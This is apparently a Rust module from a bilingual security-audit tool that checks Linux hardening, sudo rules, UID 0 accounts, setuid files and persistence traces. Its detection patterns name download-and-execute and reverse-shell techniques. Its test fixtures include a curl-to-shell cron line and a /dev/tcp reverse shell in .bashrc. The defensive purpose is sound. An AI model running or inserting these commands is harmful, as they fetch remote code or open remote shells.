//! Contrôles avancés Linux : durcissement du noyau, droits, sudo, persistance. Tout est lu sans droits particuliers ;
//! ce que seul root peut voir (sudoers) est « Non vérifié ».

use super::host::Host;
use super::{Finding, Level};

use multitool_core::i18n::tr;
use multitool_core::tf;

/// Réglages du noyau à vérifier : (fichier de `/proc/sys`, valeur attendue, gravité, libellé, commande de correction).
fn sysctls() -> Vec<(&'static str, &'static str, Level, &'static str, &'static str)> {
    vec![
    ("net/ipv4/tcp_syncookies", "1", Level::Low, tr("Protection contre l'inondation SYN (SYN cookies)", "SYN flood protection (SYN cookies)"), "sysctl -w net.ipv4.tcp_syncookies=1"),
    ("net/ipv4/conf/all/accept_redirects", "0", Level::Low, tr("Redirections ICMP acceptées", "ICMP redirects accepted"), tr("sysctl -w net.ipv4.conf.all.accept_redirects=0 (et net.ipv6.conf.all.accept_redirects=0)", "sysctl -w net.ipv4.conf.all.accept_redirects=0 (and net.ipv6.conf.all.accept_redirects=0)")),
    ("net/ipv4/conf/all/accept_source_route", "0", Level::Low, tr("Routage par la source accepté", "Source routing accepted"), "sysctl -w net.ipv4.conf.all.accept_source_route=0"),
    ("net/ipv4/conf/all/rp_filter", "1", Level::Low, tr("Filtrage du chemin inverse (rp_filter)", "Reverse path filtering (rp_filter)"), "sysctl -w net.ipv4.conf.all.rp_filter=1"),
    ("net/ipv4/icmp_echo_ignore_broadcasts", "1", Level::Low, tr("Réponse aux pings de diffusion (attaque Smurf)", "Replies to broadcast pings (Smurf attack)"), "sysctl -w net.ipv4.icmp_echo_ignore_broadcasts=1"),
    ("kernel/kptr_restrict", "1", Level::Medium, tr("Adresses du noyau visibles", "Kernel addresses visible"), "sysctl -w kernel.kptr_restrict=2"),
    ("kernel/dmesg_restrict", "1", Level::Low, tr("Journal du noyau lisible par tous", "Kernel log readable by everyone"), "sysctl -w kernel.dmesg_restrict=1"),
    ("fs/protected_symlinks", "1", Level::Medium, tr("Protection des liens symboliques", "Symbolic link protection"), "sysctl -w fs.protected_symlinks=1"),
    ("fs/protected_hardlinks", "1", Level::Medium, tr("Protection des liens physiques", "Hard link protection"), "sysctl -w fs.protected_hardlinks=1"),
    ("fs/suid_dumpable", "0", Level::Low, tr("Vidage mémoire des programmes setuid", "Memory dump of setuid programs"), "sysctl -w fs.suid_dumpable=0"),
    ]
}

/// Contrôles approfondis de Linux : réglages du noyau, routage, ptrace, AppArmor/SELinux, sudo, comptes UID 0, programmes setuid, fichiers modifiables par tous, persistance et droits du dossier personnel.
pub fn checks(host: &dyn Host) -> Vec<Finding> {
    let mut out = Vec::new();
    out.extend(sysctl(host));
    out.push(ip_forward(host));
    out.push(ptrace(host));
    out.extend(mandatory_access(host));
    out.extend(sudo(host));
    out.extend(uid_zero(host));
    out.extend(suid(host));
    out.extend(world_writable(host));
    out.extend(persistence(host));
    out.extend(home_permissions(host));
    out
}

/// Compare les réglages réseau et noyau (`/proc/sys`) aux valeurs recommandées et regroupe les écarts en un seul constat.
fn sysctl(host: &dyn Host) -> Vec<Finding> {
    let mut bad = Vec::new();
    let mut read = 0;
    let mut level = Level::Low;
    let mut fixes = Vec::new();
    let table = sysctls();
    for (path, want, lvl, label, fix) in &table {
        let Some(v) = host.read(&format!("/proc/sys/{path}")) else { continue };
        read += 1;
        let v = v.trim();
        // kptr_restrict : 1 ou 2 conviennent ; les autres réglages attendent la valeur exacte.
        let good = if *path == "kernel/kptr_restrict" { v == "1" || v == "2" } else { v == *want };
        if !good {
            bad.push(*label);
            fixes.push(*fix);
            if lvl < &level {
                level = *lvl;
            }
        }
    }
    if read == 0 {
        return vec![Finding::unknown(tr("Réglages réseau et noyau (sysctl)", "Network and kernel settings (sysctl)"), tr("/proc/sys illisible.", "/proc/sys unreadable."))];
    }
    if bad.is_empty() {
        vec![Finding::ok(tr("Réglages réseau et noyau (sysctl)", "Network and kernel settings (sysctl)"), &tf!("{read} réglage(s) de durcissement conformes.", "{read} hardening setting(s) compliant."))]
    } else {
        vec![Finding::new(level, tr("Réglages réseau et noyau à durcir", "Network and kernel settings to harden"), &tf!("{} réglage(s) faibles : {}.", "{} weak setting(s): {}.", bad.len(), bad.join(tr(" ; ", "; "))), &tf!("En root, puis à rendre permanent dans /etc/sysctl.d/99-durcissement.conf : {}.", "As root, then make permanent in /etc/sysctl.d/99-hardening.conf: {}.", fixes.join(tr(" ; ", "; "))))]
    }
}

/// Vérifie si la machine fait suivre les paquets d'un réseau à un autre (normal pour un routeur ou un VPN).
fn ip_forward(host: &dyn Host) -> Finding {
    let title = tr("Routage IP (ip_forward)", "IP routing (ip_forward)");
    match host.read("/proc/sys/net/ipv4/ip_forward").map(|s| s.trim().to_string()).as_deref() {
        Some("1") => Finding::new(Level::Low, title, tr("Cette machine fait suivre les paquets d'un réseau à un autre : normal pour un routeur, un VPN ou Docker, inutile sinon.", "This machine forwards packets from one network to another: normal for a router, a VPN or Docker, useless otherwise."), tr("Si vous n'en avez pas l'usage : sysctl -w net.ipv4.ip_forward=0", "If you have no use for it: sysctl -w net.ipv4.ip_forward=0")),
        Some(_) => Finding::ok(title, tr("Désactivé.", "Disabled.")),
        None => Finding::unknown(title, tr("Réglage illisible.", "Setting unreadable.")),
    }
}

/// Vérifie que Yama limite l'examen de la mémoire d'un programme par un autre (`ptrace_scope`).
fn ptrace(host: &dyn Host) -> Finding {
    let title = tr("Espionnage entre processus (ptrace)", "Spying between processes (ptrace)");
    match host.read("/proc/sys/kernel/yama/ptrace_scope").map(|s| s.trim().to_string()).as_deref() {
        Some("0") => Finding::new(Level::Medium, title, tr("Tout programme peut examiner la mémoire des autres programmes de l'utilisateur (ptrace_scope = 0) : un logiciel malveillant y lit mots de passe et clés.", "Any program can examine the memory of the user's other programs (ptrace_scope = 0): malware reads passwords and keys there."), tr("sysctl -w kernel.yama.ptrace_scope=1, à rendre permanent dans /etc/sysctl.d/.", "sysctl -w kernel.yama.ptrace_scope=1, to be made permanent in /etc/sysctl.d/.")),
        Some(_) => Finding::ok(title, tr("Limité par le module Yama.", "Limited by the Yama module.")),
        None => Finding::unknown(title, tr("Module Yama non disponible.", "Yama module not available.")),
    }
}

/// Vérifie qu'AppArmor ou SELinux confine les programmes.
fn mandatory_access(host: &dyn Host) -> Option<Finding> {
    let title = tr("Confinement des programmes (AppArmor / SELinux)", "Program confinement (AppArmor / SELinux)");
    let apparmor = host.read("/sys/module/apparmor/parameters/enabled").is_some_and(|s| s.trim() == "Y");
    let selinux = host.read("/sys/fs/selinux/enforce").map(|s| s.trim().to_string());
    if apparmor || selinux.as_deref() == Some("1") {
        return Some(Finding::ok(title, if apparmor { tr("AppArmor actif.", "AppArmor active.") } else { tr("SELinux en mode enforcing.", "SELinux in enforcing mode.") }));
    }
    if selinux.as_deref() == Some("0") {
        return Some(Finding::new(Level::Medium, title, tr("SELinux est installé mais en mode permissif : il signale sans bloquer.", "SELinux is installed but in permissive mode: it reports without blocking."), tr("sudo setenforce 1, puis SELINUX=enforcing dans /etc/selinux/config.", "sudo setenforce 1, then SELINUX=enforcing in /etc/selinux/config.")));
    }
    if host.read("/proc/self/status").is_none() && host.read("/sys/module/apparmor/parameters/enabled").is_none() {
        return None;
    }
    Some(Finding::new(Level::Low, title, tr("Ni AppArmor ni SELinux n'est actif : un programme compromis n'est pas confiné.", "Neither AppArmor nor SELinux is active: a compromised program is not confined."), tr("Debian/Ubuntu : sudo apt install apparmor apparmor-utils et activez-le dans les paramètres du noyau ; Fedora : SELinux est livré actif.", "Debian/Ubuntu: sudo apt install apparmor apparmor-utils and enable it in the kernel parameters; Fedora: SELinux ships enabled.")))
}

/// Cherche les droits sudo accordés sans mot de passe (`NOPASSWD`) dans `/etc/sudoers` et `sudoers.d`.
fn sudo(host: &dyn Host) -> Vec<Finding> {
    let title = tr("Droits sudo sans mot de passe", "Sudo rights without a password");
    let mut texts = Vec::new();
    let mut readable = false;
    if let Some(t) = host.read("/etc/sudoers") {
        readable = true;
        texts.push(("/etc/sudoers".to_string(), t));
    }
    for name in host.list("/etc/sudoers.d") {
        if let Some(t) = host.read(&format!("/etc/sudoers.d/{name}")) {
            readable = true;
            texts.push((format!("/etc/sudoers.d/{name}"), t));
        }
    }
    if !readable {
        return vec![Finding::unknown(title, tr("Les règles sudo ne sont lisibles que par root : relancez l'audit en administrateur.", "The sudo rules can only be read by root: run the audit again as administrator."))];
    }
    let mut risky = Vec::new();
    for (file, text) in &texts {
        for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#') && !l.is_empty()) {
            if line.contains("NOPASSWD") && line.contains("ALL") && !line.starts_with("Defaults") {
                risky.push(tf!("{file} : {}", "{file}: {}", line.split_whitespace().collect::<Vec<_>>().join(" ")));
            }
        }
    }
    if risky.is_empty() {
        vec![Finding::ok(title, tr("Aucune règle donnant tous les droits sans mot de passe.", "No rule granting all rights without a password."))]
    } else {
        vec![Finding::new(Level::High, title, &tf!("Règle(s) : {}. Tout programme lancé par ce compte devient root sans rien demander.", "Rule(s): {}. Any program run by this account becomes root without asking anything.", risky.join(tr(" ; ", "; "))), tr("Ouvrez avec sudo visudo -f <fichier> et retirez NOPASSWD, ou limitez la règle à des commandes précises.", "Open with sudo visudo -f <file> and remove NOPASSWD, or limit the rule to specific commands."))]
    }
}

/// Cherche les comptes autres que root qui ont l'identifiant 0, donc tous les droits.
fn uid_zero(host: &dyn Host) -> Option<Finding> {
    let passwd = host.read("/etc/passwd")?;
    let extra: Vec<&str> = passwd.lines().filter_map(|l| { let f: Vec<&str> = l.split(':').collect(); (f.get(2) == Some(&"0") && f.first() != Some(&"root")).then(|| f[0]) }).collect();
    Some(if extra.is_empty() {
        Finding::ok(tr("Comptes avec les droits de root (UID 0)", "Accounts with root rights (UID 0)"), tr("Seul root a l'UID 0.", "Only root has UID 0."))
    } else {
        Finding::new(Level::Critical, tr("Compte caché avec les droits de root", "Hidden account with root rights"), &tf!("Compte(s) autre(s) que root ayant l'UID 0 : {}. C'est une porte dérobée classique.", "Account(s) other than root with UID 0: {}. This is a classic backdoor.", extra.join(", ")), tr("Si vous ne l'avez pas créé : verrouillez-le (sudo usermod -L <compte>), supprimez-le, puis faites analyser la machine, elle est probablement compromise.", "If you did not create it: lock it (sudo usermod -L <account>), delete it, then have the machine analysed, it is probably compromised."))
    })
}

/// Programmes setuid courants et attendus (nom de fichier seul).
const KNOWN_SUID: &[&str] = &["sudo", "su", "passwd", "chsh", "chfn", "gpasswd", "newgrp", "mount", "umount", "ping", "ping6", "pkexec", "fusermount", "fusermount3", "ssh-keysign", "unix_chkpwd", "pam_timestamp_check", "dbus-daemon-launch-helper", "chage", "expiry", "crontab", "at", "newuidmap", "newgidmap", "traceroute6.iputils", "mount.nfs", "polkit-agent-helper-1", "Xorg.wrap", "snap-confine", "vmware-user-suid-wrapper", "ksu", "staprun", "userhelper", "mtr-packet", "bwrap", "doas", "sg", "ntfs-3g", "mount.cifs", "unix2_chkpwd", "pt_chown", "lppasswd", "ssh-agent", "kismet_capture", "ubuntu-core-launcher", "VBoxHeadless", "VBoxSDL", "VirtualBoxVM", "VBoxNetAdpCtl", "VBoxNetDHCP", "VBoxNetNAT", "VBoxVolInfo"];

/// Cherche les programmes setuid inattendus (hors liste de programmes courants) dans les dossiers usuels.
fn suid(host: &dyn Host) -> Option<Finding> {
    let out = host.run("find", &["/usr", "/bin", "/sbin", "/opt", "/home", "/tmp", "/var/tmp", "-xdev", "-type", "f", "-perm", "-4000"])?;
    let odd: Vec<&str> = out.lines().map(str::trim).filter(|p| !p.is_empty()).filter(|p| { let name = p.rsplit('/').next().unwrap_or(p); !KNOWN_SUID.contains(&name) || p.starts_with("/tmp") || p.starts_with("/home") || p.starts_with("/var/tmp") }).collect();
    Some(if odd.is_empty() {
        Finding::ok(tr("Programmes setuid inattendus", "Unexpected setuid programs"), tr("Uniquement des programmes setuid courants.", "Only common setuid programs."))
    } else {
        let dangerous = odd.iter().any(|p| p.starts_with("/tmp") || p.starts_with("/home") || p.starts_with("/var/tmp"));
        Finding::new(if dangerous { Level::Critical } else { Level::Medium }, tr("Programmes setuid inattendus", "Unexpected setuid programs"), &tf!("{} programme(s) s'exécutent avec les droits de leur propriétaire (souvent root) : {}.{}", "{} program(s) run with the rights of their owner (often root): {}.{}", odd.len(), odd.iter().take(6).copied().collect::<Vec<_>>().join(", "), if dangerous { tr(" Certains sont dans un dossier utilisateur ou temporaire : c'est typique d'une élévation de privilèges.", " Some are in a user or temporary folder: this is typical of a privilege escalation.") } else { "" }), tr("Pour chacun : dpkg -S <chemin> (ou rpm -qf) pour savoir quel paquet l'a installé. Si aucun : sudo chmod u-s <chemin> et analysez-le. Retirez le bit setuid des programmes inutiles.", "For each one: dpkg -S <path> (or rpm -qf) to find out which package installed it. If none: sudo chmod u-s <path> and analyse it. Remove the setuid bit from unneeded programs."))
    })
}

/// Cherche les fichiers système modifiables par tous les utilisateurs.
fn world_writable(host: &dyn Host) -> Option<Finding> {
    let out = host.run("find", &["/etc", "/usr/local/bin", "/usr/local/sbin", "/usr/bin", "/usr/sbin", "-xdev", "-type", "f", "-perm", "-0002"])?;
    let files: Vec<&str> = out.lines().map(str::trim).filter(|l| !l.is_empty()).collect();
    Some(if files.is_empty() {
        Finding::ok(tr("Fichiers système modifiables par tous", "System files writable by everyone"), tr("Aucun dans /etc ni dans les dossiers de programmes.", "None in /etc or in the program folders."))
    } else {
        Finding::new(Level::High, tr("Fichiers système modifiables par tous", "System files writable by everyone"), &tf!("{} fichier(s) que n'importe quel utilisateur peut modifier : {}. Un simple compte peut y glisser du code exécuté par root.", "{} file(s) that any user can modify: {}. A simple account can slip code into them that is run by root.", files.len(), files.iter().take(5).copied().collect::<Vec<_>>().join(", ")), tr("En root : chmod o-w <fichier> pour chacun, puis vérifiez qu'ils n'ont pas été altérés (dpkg -V / rpm -Va).", "As root: chmod o-w <file> for each one, then check they have not been tampered with (dpkg -V / rpm -Va)."))
    })
}

/// Cherche les traces de persistance : `ld.so.preload`, tâches cron suspectes, lancements automatiques et scripts de session.
fn persistence(host: &dyn Host) -> Vec<Finding> {
    let mut out = Vec::new();
    if let Some(t) = host.read("/etc/ld.so.preload") {
        let libs: Vec<&str> = t.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).collect();
        if !libs.is_empty() {
            out.push(Finding::new(Level::Critical, tr("Bibliothèque préchargée dans tous les programmes", "Library preloaded into every program"), &tf!("/etc/ld.so.preload charge : {}. C'est la technique des rootkits pour se cacher et espionner tous les programmes.", "/etc/ld.so.preload loads: {}. This is the technique rootkits use to hide and spy on every program.", libs.join(", ")), tr("Si vous ne l'avez pas voulu : videz ce fichier, redémarrez, et faites analyser la machine (chkrootkit, rkhunter) ; réinstallez en cas de doute.", "If you did not intend this: empty this file, restart, and have the machine analysed (chkrootkit, rkhunter); reinstall if in doubt.")));
        }
    }
    let mut bad = Vec::new();
    let mut files = vec!["/etc/crontab".to_string()];
    for dir in ["/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs"] {
        for n in host.list(dir) {
            files.push(format!("{dir}/{n}"));
        }
    }
    for f in &files {
        let Some(text) = host.read(f) else { continue };
        for line in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
            let l = line.to_lowercase();
            let net = (l.contains("curl ") || l.contains("wget ")) && (l.contains("| sh") || l.contains("|sh") || l.contains("| bash") || l.contains("|bash"));
            let odd = l.contains("/tmp/") || l.contains("/dev/shm") || l.contains("/dev/tcp/") || l.contains("base64 -d") || l.contains("nc -e");
            if net || odd {
                bad.push(tf!("{f} : {}", "{f}: {}", line.chars().take(80).collect::<String>()));
            }
        }
    }
    if !bad.is_empty() {
        out.push(Finding::new(Level::High, tr("Tâches cron suspectes", "Suspicious cron jobs"), &tf!("{} tâche(s) planifiée(s) : {}.", "{} scheduled task(s): {}.", bad.len(), bad.iter().take(3).cloned().collect::<Vec<_>>().join(tr(" ; ", "; "))), tr("Éditez la table concernée (crontab -e ou le fichier de /etc/cron.d), retirez la ligne, et cherchez le programme qui l'a ajoutée.", "Edit the table concerned (crontab -e or the file in /etc/cron.d), remove the line, and look for the program that added it.")));
    }
    let mut autostart = Vec::new();
    if let Some(home) = host.home() {
        for n in host.list(&format!("{home}/.config/autostart")) {
            if let Some(t) = host.read(&format!("{home}/.config/autostart/{n}")) {
                let l = t.to_lowercase();
                if l.lines().any(|x| x.starts_with("exec=") && (x.contains("/tmp/") || x.contains("curl ") || x.contains("wget ") || x.contains("base64") || x.contains("/dev/shm") || x.contains("nc -e") || x.contains("bash -c"))) {
                    autostart.push(n);
                }
            }
        }
        for rc in [".bashrc", ".profile", ".zshrc", ".bash_profile"] {
            if let Some(t) = host.read(&format!("{home}/{rc}")) {
                let l = t.to_lowercase();
                if l.lines().any(|x| { let x = x.trim(); !x.starts_with('#') && (x.contains("/dev/tcp/") || (x.contains("curl ") || x.contains("wget ")) && (x.contains("| sh") || x.contains("|sh") || x.contains("| bash") || x.contains("|bash")) || x.contains("base64 -d") && x.contains("| sh")) }) {
                    autostart.push(rc.to_string());
                }
            }
        }
    }
    if !autostart.is_empty() {
        out.push(Finding::new(Level::High, tr("Lancement automatique suspect dans votre session", "Suspicious automatic launch in your session"), &tf!("Fichier(s) exécutés à l'ouverture de session : {}. Ils téléchargent, décodent ou ouvrent une connexion distante.", "File(s) run when your session opens: {}. They download, decode or open a remote connection.", autostart.join(", ")), tr("Ouvrez chaque fichier, supprimez les lignes que vous n'avez pas écrites, puis changez vos mots de passe et vérifiez ~/.ssh/authorized_keys.", "Open each file, delete the lines you did not write, then change your passwords and check ~/.ssh/authorized_keys.")));
    }
    out
}

/// Vérifie que le dossier personnel n'est pas ouvert en écriture, ni en lecture, aux autres utilisateurs.
fn home_permissions(host: &dyn Host) -> Option<Finding> {
    let home = host.home()?;
    let mode = host.mode(&home)?;
    let title = tr("Droits du dossier personnel", "Home folder permissions");
    Some(if mode & 0o002 != 0 {
        Finding::new(Level::High, title, &tf!("Votre dossier personnel est modifiable par tous (droits {mode:o}).", "Your home folder is writable by everyone (permissions {mode:o})."), tr("chmod o-w ~ (et idéalement chmod 750 ~)", "chmod o-w ~ (and ideally chmod 750 ~)"))
    } else if mode & 0o005 != 0 {
        Finding::new(Level::Low, title, &tf!("Votre dossier personnel est lisible par les autres utilisateurs (droits {mode:o}).", "Your home folder is readable by other users (permissions {mode:o})."), tr("chmod 750 ~ si la machine est partagée.", "chmod 750 ~ if the machine is shared."))
    } else {
        Finding::ok(title, &tf!("Réservé à votre compte (droits {mode:o}).", "Reserved to your account (permissions {mode:o})."))
    })
}

#[cfg(test)]
mod tests {
    use super::super::host::FakeHost;
    use super::*;

    fn find<'a>(f: &'a [Finding], title: &str) -> &'a Finding {
        f.iter().find(|x| x.title.starts_with(title)).unwrap_or_else(|| panic!("{title} : {:?}", f.iter().map(|x| &x.title).collect::<Vec<_>>()))
    }

    fn hardened() -> FakeHost {
        let mut h = FakeHost::linux_good();
        for (p, w, ..) in sysctls() {
            h.files.insert(format!("/proc/sys/{p}"), format!("{w}\n"));
        }
        h.files.insert("/proc/sys/net/ipv4/ip_forward".into(), "0\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "1\n".into());
        h.files.insert("/sys/module/apparmor/parameters/enabled".into(), "Y\n".into());
        h.files.insert("/etc/sudoers".into(), "root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n".into());
        h.files.insert("/etc/passwd".into(), "root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n".into());
        h.commands.insert("find".into(), String::new());
        h.modes.insert("/home/eliot".into(), 0o750);
        h
    }

    #[test]
    fn a_hardened_machine_is_conform() {
        let f = checks(&hardened());
        for x in &f {
            assert_eq!(x.level, Level::Ok, "{} : {}", x.title, x.detail);
        }
        assert!(f.len() >= 8);
    }

    #[test]
    fn weak_kernel_settings_are_listed_with_one_fix_line() {
        let mut h = hardened();
        h.files.insert("/proc/sys/net/ipv4/conf/all/accept_redirects".into(), "1\n".into());
        h.files.insert("/proc/sys/kernel/kptr_restrict".into(), "0\n".into());
        h.files.insert("/proc/sys/net/ipv4/ip_forward".into(), "1\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "0\n".into());
        let f = checks(&h);
        let s = find(&f, "Réglages réseau et noyau à durcir");
        assert_eq!(s.level, Level::Medium);
        assert!(s.detail.contains("Redirections") && s.fix.contains("kptr_restrict=2"));
        assert_eq!(find(&f, "Routage IP").level, Level::Low);
        assert_eq!(find(&f, "Espionnage entre processus").level, Level::Medium);
    }

    #[test]
    fn sudo_uid0_suid_and_writable_files() {
        let mut h = hardened();
        h.files.insert("/etc/sudoers.d/90-cloud".into(), "bob ALL=(ALL) NOPASSWD:ALL\n".into());
        h.files.insert("/etc/passwd".into(), "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n".into());
        h.commands.insert("find".into(), "/usr/bin/sudo\n/usr/bin/passwd\n/usr/bin/pkexec\n/usr/local/bin/helper\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Droits sudo").level, Level::High);
        let uid = find(&f, "Compte caché");
        assert_eq!(uid.level, Level::Critical);
        assert!(uid.detail.contains("toor"));
        let suid = find(&f, "Programmes setuid inattendus");
        assert_eq!(suid.level, Level::Medium);
        assert!(suid.detail.contains("helper") && !suid.detail.contains("/usr/bin/sudo"));
        let mut h2 = hardened();
        h2.commands.insert("find".into(), "/tmp/.x/rootme\n".into());
        assert_eq!(find(&checks(&h2), "Programmes setuid inattendus").level, Level::Critical);
    }

    #[test]
    fn unreadable_sudoers_is_unverified_not_conform() {
        let mut h = hardened();
        h.files.remove("/etc/sudoers");
        assert_eq!(find(&checks(&h), "Droits sudo").level, Level::Unknown);
    }

    #[test]
    fn persistence_traces_are_found() {
        let mut h = hardened();
        h.files.insert("/etc/ld.so.preload".into(), "/usr/lib/libhide.so\n".into());
        h.files.insert("/etc/cron.d/update".into(), "*/5 * * * * root curl -s http://x.example/a | sh\n".into());
        h.files.insert("/home/eliot/.bashrc".into(), "# normal\nalias ll='ls -l'\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Bibliothèque préchargée").level, Level::Critical);
        assert_eq!(find(&f, "Tâches cron suspectes").level, Level::High);
        assert!(find(&f, "Lancement automatique suspect").detail.contains(".bashrc"));
        let mut clean = hardened();
        clean.files.insert("/etc/cron.d/backup".into(), "0 3 * * * root /usr/local/bin/backup.sh\n".into());
        clean.files.insert("/home/eliot/.bashrc".into(), "alias ll='ls -l'\n".into());
        assert!(checks(&clean).iter().all(|x| x.level == Level::Ok));
    }

    #[test]
    fn selinux_permissive_and_open_home() {
        let mut h = hardened();
        h.files.remove("/sys/module/apparmor/parameters/enabled");
        h.files.insert("/sys/fs/selinux/enforce".into(), "0\n".into());
        h.modes.insert("/home/eliot".into(), 0o777);
        h.commands.insert("find".into(), "/etc/cron.hourly/x\n".into());
        let f = checks(&h);
        assert_eq!(find(&f, "Confinement").level, Level::Medium);
        assert_eq!(find(&f, "Droits du dossier personnel").level, Level::High);
        assert_eq!(find(&f, "Fichiers système modifiables").level, Level::High);
    }

    #[test]
    fn every_problem_has_a_fix() {
        let mut h = FakeHost::linux_bad();
        h.files.insert("/etc/ld.so.preload".into(), "/x.so\n".into());
        h.files.insert("/etc/sudoers".into(), "a ALL=(ALL) NOPASSWD: ALL\n".into());
        h.files.insert("/proc/sys/kernel/yama/ptrace_scope".into(), "0\n".into());
        h.files.insert("/proc/sys/net/ipv4/tcp_syncookies".into(), "0\n".into());
        h.commands.insert("find".into(), "/tmp/a\n".into());
        for x in checks(&h).iter().filter(|x| x.level < Level::Ok) {
            assert!(!x.fix.is_empty() && !x.detail.is_empty(), "{}", x.title);
        }
    }
}
